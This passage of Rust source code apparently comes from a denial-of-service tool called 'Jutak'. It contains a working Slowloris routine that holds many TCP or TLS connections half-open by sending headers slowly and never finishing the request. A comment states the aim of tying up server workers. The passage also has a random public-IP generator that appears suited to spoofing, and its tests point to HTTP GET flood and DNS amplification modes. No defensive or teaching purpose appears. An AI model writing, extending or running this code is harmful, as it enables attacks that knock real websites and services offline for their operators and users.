        let a = rng.range(1, 223) as u8;
        let b = rng.range(0, 255) as u8;
        let c = rng.range(0, 255) as u8;
        let d = rng.range(1, 254) as u8;
        let ip = Ipv4Addr::new(a, b, c, d);
        if !(ip.is_private()
            || ip.is_loopback()
            || ip.is_link_local()
            || ip.is_multicast()
            || ip.is_broadcast())
        {
            return ip;
        }
    }
}

struct Rng {
    state: u64,
}

impl Rng {
    fn new(seed: u64) -> Self {
        let nanos = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .map(|d| d.as_nanos() as u64)
            .unwrap_or(0x9e37_79b9_7f4a_7c15);
        Self {
            state: (seed ^ nanos).max(1),
        }
    }

    fn next(&mut self) -> u64 {
        let mut x = self.state;
        x ^= x >> 12;
        x ^= x << 25;
        x ^= x >> 27;
        self.state = x;
        x.wrapping_mul(0x2545_f491_4f6c_dd1d)
    }

    /// Inclusive range.
    fn range(&mut self, lo: u64, hi: u64) -> u64 {
        if hi <= lo {
            return lo;
        }
        lo + self.next() % (hi - lo + 1)
    }
}

#[allow(clippy::too_many_arguments)]
async fn slowloris(
    host: &str,
    ip: IpAddr,
    port: u16,
    tls: bool,
    path: &str,
    connections: usize,
    duration: Duration,
    timeout: Duration,
    metrics: Arc<Metrics>,
) -> Result<(), String> {
    let tls_config = if tls {
        let mut roots = tokio_rustls::rustls::RootCertStore::empty();
        roots.extend(webpki_roots::TLS_SERVER_ROOTS.iter().cloned());
        // Both aws-lc-rs and ring are compiled in through the dependency tree,
        // so rustls cannot pick a process-wide default on its own.
        let provider = tokio_rustls::rustls::crypto::aws_lc_rs::default_provider();
        let config = tokio_rustls::rustls::ClientConfig::builder_with_provider(Arc::new(provider))
            .with_safe_default_protocol_versions()
            .map_err(|e| format!("tls config: {e}"))?
            .with_root_certificates(roots)
            .with_no_client_auth();
        Some(Arc::new(config))
    } else {
        None
    };
    let host = host.to_string();
    let path = path.to_string();
    let deadline = Instant::now() + duration;
    let mut handles = Vec::with_capacity(connections);

    for _ in 0..connections {
        let m = metrics.clone();
        let host = host.clone();
        let path = path.clone();
        let tls_config = tls_config.clone();
        handles.push(tokio::spawn(async move {
            let addr = SocketAddr::new(ip, port);
            let mut retry_delay = Duration::from_millis(500);
            while Instant::now() < deadline {
                let stream = match tokio::time::timeout(timeout, TcpStream::connect(addr)).await {
                    Ok(Ok(stream)) => stream,
                    _ => {
                        m.errors.fetch_add(1, Ordering::Relaxed);
                        tokio::time::sleep(retry_delay.min(Duration::from_secs(2))).await;
                        retry_delay = (retry_delay * 2).min(Duration::from_secs(4));
                        continue;
                    }
                };
                retry_delay = Duration::from_millis(500);
                m.sent.fetch_add(1, Ordering::Relaxed);

                if let Some(config) = tls_config.clone() {
                    let server_name =
                        match tokio_rustls::rustls::pki_types::ServerName::try_from(host.clone()) {
                            Ok(name) => name,
                            Err(_) => {
                                m.errors.fetch_add(1, Ordering::Relaxed);
                                continue;
                            }
                        };
                    let connector = tokio_rustls::TlsConnector::from(config);
                    match tokio::time::timeout(timeout, connector.connect(server_name, stream))
                        .await
                    {
                        Ok(Ok(stream)) => {
                            run_slowloris_stream(stream, &host, &path, deadline, m.clone()).await;
                        }
                        _ => {
                            m.errors.fetch_add(1, Ordering::Relaxed);
                        }
                    }
                } else {
                    run_slowloris_stream(stream, &host, &path, deadline, m.clone()).await;
                }
            }
        }));
    }

    for handle in handles {
        let _ = handle.await;
    }
    Ok(())
}

async fn run_slowloris_stream<S>(
    mut stream: S,
    host: &str,
    path: &str,
    deadline: Instant,
    metrics: Arc<Metrics>,
) where
    S: tokio::io::AsyncWrite + Unpin,
{
    let request = format!(
        "GET {path} HTTP/1.1\r\nHost: {host}\r\nUser-Agent: JutakSlowloris/1.0\r\nAccept: */*\r\n"
    );
    let mut sent_headers = 0u64;
    if stream.write_all(request.as_bytes()).await.is_ok() {
        let _ = stream.flush().await;
        metrics
            .bytes_sent
            .fetch_add(request.len() as u64, Ordering::Relaxed);
    } else {
        metrics.errors.fetch_add(1, Ordering::Relaxed);
        return;
    }

    // Never send the final CRLF: the request stays half-open and keeps a
    // worker busy until the server or our duration gives up.
    while Instant::now() < deadline {
        let remaining = deadline.saturating_duration_since(Instant::now());
        tokio::time::sleep(remaining.min(Duration::from_millis(SLOWLORIS_KEEPALIVE_MS))).await;
        if Instant::now() >= deadline {
            break;
        }
        sent_headers = sent_headers.wrapping_add(1);
        let line = format!("X-Jutak-Keepalive: {sent_headers}\r\n");
        if tokio::time::timeout(Duration::from_secs(5), async {
            stream.write_all(line.as_bytes()).await?;
            stream.flush().await
        })
        .await
        .is_ok()
        {
            metrics
                .bytes_sent
                .fetch_add(line.len() as u64, Ordering::Relaxed);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn checksum_matches_known_icmp_echo_request() {
        // Header + "abcd" payload computed with the standard internet checksum.
        let mut packet = vec![8u8, 0, 0, 0, 0x12, 0x34, 0, 1];
        packet.extend_from_slice(b"abcd");
        let sum = checksum(&packet);
        packet[2..4].copy_from_slice(&sum.to_be_bytes());
        assert_eq!(checksum(&packet), 0);
    }

    #[test]
    fn dns_query_encodes_labels_and_qtype() {
        let query = build_dns_query("example.com", 255, 0x1234);
        assert_eq!(&query[0..2], &[0x12, 0x34]);
        assert_eq!(&query[2..4], &[0x01, 0x00]);
        assert!(query.windows(8).any(|w| w == b"\x07example"));
        assert_eq!(&query[query.len() - 4..], &[0, 0xff, 0, 1]);
    }

    #[test]
    fn ipv4_header_has_valid_checksum() {
        let packet = build_ipv4(
            Ipv4Addr::new(10, 0, 0, 1),
            Ipv4Addr::new(10, 0, 0, 2),
            6,
            &[0u8; 20],
            7,
        );
        assert_eq!(checksum(&packet[..20]), 0);
        assert_eq!(packet[0], 0x45);
        assert_eq!(packet[9], 6);
    }

    #[test]
    fn rng_range_is_inclusive_and_bounded() {
        let mut rng = Rng::new(42);
        for _ in 0..1_000 {
            let value = rng.range(10, 20);
            assert!((10..=20).contains(&value));
        }
    }

    #[test]
    fn mode_serialization_matches_frontend_contract() {
        let raw = serde_json::to_string(&AttackMode::HttpGetFlood).unwrap();
        assert_eq!(raw, "\"http_get_flood\"");
        let parsed: AttackMode = serde_json::from_str("\"dns_amplification\"").unwrap();
        assert_eq!(parsed, AttackMode::DnsAmplification);
    }
}
